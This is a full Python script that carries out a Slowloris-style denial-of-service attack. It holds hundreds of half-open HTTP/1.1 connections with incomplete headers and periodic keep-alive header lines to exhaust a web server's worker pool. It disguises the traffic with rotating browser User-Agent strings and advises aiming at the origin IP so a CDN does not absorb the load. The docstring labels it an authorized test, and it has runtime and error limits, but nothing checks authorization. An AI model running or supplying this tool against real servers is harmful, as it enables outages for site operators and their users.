#!/usr/bin/env python3
"""Slowloris-style connection-exhaustion test (authorized, single-operator).

Holds many half-open TCP connections with incomplete HTTP/1.1 request
headers so the server's per-connection worker pool fills up. HTTP/1.1 only:
HTTP/2 multiplexes streams and HPACK-compresses headers, so the
"headers in progress" state this technique needs is not available.

If the target sits behind a CDN that terminates TCP at the edge (Cloudflare,
Akamai, Fastly), the slow connections terminate at the edge, not at the
origin — the tool will show active connections but the origin sees none.
Check that the URL resolves to the origin IP before trusting the numbers.
"""
import argparse
import asyncio
import errno
import random
import signal
import ssl
import sys
import time
from collections import Counter
from urllib.parse import urlparse

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
]

ACCEPT_LANGS = [
    "en-US,en;q=0.9",
    "en-GB,en;q=0.8",
    "fa-IR,fa;q=0.9,en;q=0.5",
    "de-DE,de;q=0.9,en;q=0.5",
    "fr-FR,fr;q=0.9,en;q=0.5",
]


class Config:
    def __init__(self, args):
        self.host = args.host
        self.port = args.port
        self.path = args.path
        self.host_header = args.host_header or args.host
        self.connections = args.connections
        self.interval = args.interval
        self.reconnect_delay = args.reconnect_delay
        self.ramp = args.ramp
        self.tls = args.tls
        self.connect_timeout = args.connect_timeout
        self.max_runtime = args.max_runtime
        self.max_total = args.max_total
        self.max_errors = args.max_errors
        self.stats_every = args.stats_every


class Stats:
    def __init__(self):
        self.active = 0
        self.peak = 0
        self.opened = 0
        self.reconnects = 0
        self.open_failures = Counter()
        self.closed_by_server = 0
        self.closed_by_client = 0
        self.responses = Counter()
        self.lifetimes = []
        self.window_errors = 0
        self.window_total = 0

    def record_open_success(self):
        self.opened += 1
        self.active += 1
        if self.active > self.peak:
            self.peak = self.active
        self.window_total += 1

    def record_reconnect(self):
        self.reconnects += 1

    def record_open_failure(self, exc):
        self.open_failures[self._exc_key(exc)] += 1
        self.window_errors += 1
        self.window_total += 1

    def record_close_by_server(self):
        self.active -= 1
        self.closed_by_server += 1
        self.window_errors += 1

    def record_close_by_client(self):
        self.active -= 1
        self.closed_by_client += 1

    def record_response(self, status):
        self.responses[status] += 1

    def record_lifetime(self, dt):
        self.lifetimes.append(dt)

    def error_rate(self):
        if self.window_total == 0:
            return 0.0
        return self.window_errors / self.window_total

    def reset_window(self):
        self.window_errors = 0
        self.window_total = 0

    @staticmethod
    def _exc_key(exc):
        if isinstance(exc, OSError) and exc.errno:
            return errno.errorcode.get(exc.errno, f"errno_{exc.errno}")
        return type(exc).__name__


def parse_status(line: bytes) -> int:
    try:
        text = line.decode("ascii", errors="ignore")
        parts = text.split(" ", 2)
        if len(parts) >= 2 and parts[0].startswith("HTTP/"):
            return int(parts[1])
    except (ValueError, IndexError):
        pass
    return 0


async def open_conn(cfg: Config):
    if cfg.tls:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        return await asyncio.wait_for(
            asyncio.open_connection(cfg.host, cfg.port, ssl=ctx),
            timeout=cfg.connect_timeout,
        )
    return await asyncio.wait_for(
        asyncio.open_connection(cfg.host, cfg.port),
        timeout=cfg.connect_timeout,
    )


def build_partial_request(cfg: Config) -> bytes:
    lines = [
        f"GET {cfg.path} HTTP/1.1",
        f"Host: {cfg.host_header}",
        f"User-Agent: {random.choice(USER_AGENTS)}",
        f"Accept-Language: {random.choice(ACCEPT_LANGS)}",
    ]
    # Each line ends with CRLF, but the terminating CRLFCRLF is omitted
    return ("\r\n".join(lines) + "\r\n").encode("ascii")


def build_keepalive_header() -> bytes:
    name = f"X-{random.randrange(16**6):06x}"
    value = f"{random.randrange(16**8):08x}"
    return f"{name}: {value}\r\n".encode("ascii")


async def hold_connection(reader, writer, cfg: Config, stats: Stats, stop: asyncio.Event) -> str:
    """Hold the connection until the server closes or stop is set.

    Returns "server" if the server closed, "client" if stop was set.
    Records any HTTP response status in stats.
    """
    try:
        writer.write(build_partial_request(cfg))
        await writer.drain()
    except (ConnectionError, OSError):
        return "server"

    while not stop.is_set():
        jitter = cfg.interval * (0.7 + random.random() * 0.6)
        deadline = time.monotonic() + jitter
        got_data = False
        while not stop.is_set() and time.monotonic() < deadline:
            remaining = deadline - time.monotonic()
            poll = min(remaining, 0.5)
            try:
                data = await asyncio.wait_for(reader.read(1), timeout=poll)
            except asyncio.TimeoutError:
                continue
            except (ConnectionError, OSError):
                return "server"
            got_data = True
            break
        if stop.is_set():
            return "client"
        if not got_data:
            try:
                writer.write(build_keepalive_header())
                await writer.drain()
            except (ConnectionError, OSError):
                return "server"
            continue
        if data == b"":
            return "server"
        try:
            rest = await asyncio.wait_for(reader.readline(), timeout=1.0)
            status = parse_status(data + rest)
            stats.record_response(status)
        except (asyncio.TimeoutError, ConnectionError, OSError):
            stats.record_response(0)
        return "server"
    return "client"


async def worker(idx: int, total: int, cfg: Config, stats: Stats, stop: asyncio.Event, sem: asyncio.Semaphore):
    if cfg.ramp > 0:
        delay = idx * cfg.ramp / total
        if delay > 0:
            try:
                await asyncio.wait_for(stop.wait(), timeout=delay)
                return
            except asyncio.TimeoutError:
                pass

    had_open = False
    async with sem:
        while not stop.is_set():
            t0 = time.monotonic()
            try:
                reader, writer = await open_conn(cfg)
            except (OSError, asyncio.TimeoutError) as e:
                stats.record_open_failure(e)
                try:
                    await asyncio.wait_for(stop.wait(), timeout=cfg.reconnect_delay)
                except asyncio.TimeoutError:
                    pass
                continue

            if had_open:
                stats.record_reconnect()
            had_open = True
            stats.record_open_success()

            reason = "client"
            try:
                reason = await hold_connection(reader, writer, cfg, stats, stop)
            except (ConnectionError, OSError):
                reason = "server"
            except asyncio.CancelledError:
                reason = "client"
                raise
            finally:
                if reason == "server":
                    stats.record_close_by_server()
                else:
                    stats.record_close_by_client()
                stats.record_lifetime(time.monotonic() - t0)
                try:
                    writer.close()
                except (ConnectionError, OSError):
                    pass
                try:
                    await asyncio.wait_for(writer.wait_closed(), timeout=1.0)
                except (asyncio.TimeoutError, ConnectionError, OSError, asyncio.CancelledError):
                    pass

            if stop.is_set():
                break
            try:
                await asyncio.wait_for(stop.wait(), timeout=cfg.reconnect_delay)
            except asyncio.TimeoutError:
                pass


async def stats_reporter(cfg: Config, stats: Stats, stop: asyncio.Event):
    while not stop.is_set():
        try:
            await asyncio.wait_for(stop.wait(), timeout=cfg.stats_every)
            return
        except asyncio.TimeoutError:
            pass
        print(
            f"active={stats.active}/{cfg.connections} "
            f"opened={stats.opened} reconn={stats.reconnects} "
            f"server_closed={stats.closed_by_server} "
            f"resp_4xx={stats.responses.get(400, 0) + stats.responses.get(408, 0)}",
            flush=True,
        )
        if cfg.max_errors > 0 and stats.error_rate() > cfg.max_errors:
            print(
                f"circuit breaker: error rate {stats.error_rate():.1%} > {cfg.max_errors:.1%}, stopping",
                flush=True,
            )
            stop.set()
            return
        stats.reset_window()


def print_summary(cfg: Config, stats: Stats, elapsed: float):
    print()
    print("=== Slowloris test summary ===")
    print(f"duration: {elapsed:.1f}s")
    print(f"active at end: {stats.active}/{cfg.connections}")
    print(f"peak connections: {stats.peak}")
    print(f"total opened: {stats.opened}")
    print(f"reconnects: {stats.reconnects}")
    if stats.open_failures:
        breakdown = ", ".join(f"{k}={v}" for k, v in stats.open_failures.most_common())
        print(f"failed opens: {sum(stats.open_failures.values())} ({breakdown})")
    else:
        print("failed opens: 0")
    print(f"closed by server: {stats.closed_by_server}")
    print(f"closed by client: {stats.closed_by_client}")
    if stats.lifetimes:
        mean = sum(stats.lifetimes) / len(stats.lifetimes)
        print(f"mean connection lifetime: {mean:.2f}s")
    if stats.responses:
        breakdown = ", ".join(f"{k}={v}" for k, v in stats.responses.most_common())
        print(f"responses: {breakdown}")
    else:
        print("responses: none")


def parse_args(argv):
    p = argparse.ArgumentParser(
        description=__doc__,
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("--url", help="target URL; --host and --port override")
    p.add_argument("--host", help="target host (overrides URL)")
    p.add_argument("--port", type=int, help="target port (overrides URL)")
    p.add_argument("--path", default="/", help="request path")
    p.add_argument("--host-header", help="Host header value (defaults to host)")
    p.add_argument("--connections", type=int, default=500)
    p.add_argument("--interval", type=float, default=8.0)
    p.add_argument("--reconnect-delay", type=float, default=1.0)
    p.add_argument("--ramp", type=float, default=10.0)
    p.add_argument("--tls", action="store_true")
    p.add_argument("--connect-timeout", type=float, default=5.0)
    p.add_argument("--max-runtime", type=float, default=0.0)
    p.add_argument("--max-total", type=int, default=0)
    p.add_argument("--max-errors", type=float, default=0.0)
    p.add_argument("--stats-every", type=float, default=5.0)
    return p.parse_args(argv)


def main(argv):
    args = parse_args(argv)
    if args.url:
        parsed = urlparse(args.url)
        args.host = args.host or parsed.hostname
        args.port = args.port or (parsed.port or (443 if parsed.scheme == "https" else 80))
        if parsed.scheme == "https" and not args.tls:
            args.tls = True
        if parsed.path and args.path == "/":
            args.path = parsed.path
    if not args.host:
        print("error: --url or --host required", file=sys.stderr)
        return 2
    if not args.port:
        args.port = 443 if args.tls else 80

    cfg = Config(args)
    stats = Stats()

    async def run():
        stop = asyncio.Event()
        loop = asyncio.get_running_loop()

        def on_signal():
            stop.set()

        for sig in (signal.SIGINT, signal.SIGTERM):
            try:
                loop.add_signal_handler(sig, on_signal)
            except NotImplementedError:
                pass

        sem = asyncio.Semaphore(cfg.connections)
        workers = [
            asyncio.create_task(worker(i, cfg.connections, cfg, stats, stop, sem))
            for i in range(cfg.connections)
        ]
        reporter = asyncio.create_task(stats_reporter(cfg, stats, stop))

        t0 = time.monotonic()
        tasks = workers + [reporter]

        while not stop.is_set():
            await asyncio.sleep(0.2)
            if cfg.max_runtime > 0 and time.monotonic() - t0 >= cfg.max_runtime:
                stop.set()
                break
            if cfg.max_total > 0 and stats.opened >= cfg.max_total:
                stop.set()
                break

        done, pending = await asyncio.wait(tasks, timeout=5.0)
        for t in pending:
            t.cancel()
        await asyncio.gather(*pending, return_exceptions=True)

        elapsed = time.monotonic() - t0
        print_summary(cfg, stats, elapsed)
        return 0

    return asyncio.run(run())


if __name__ == "__main__":
    raise SystemExit(main(sys.argv[1:]))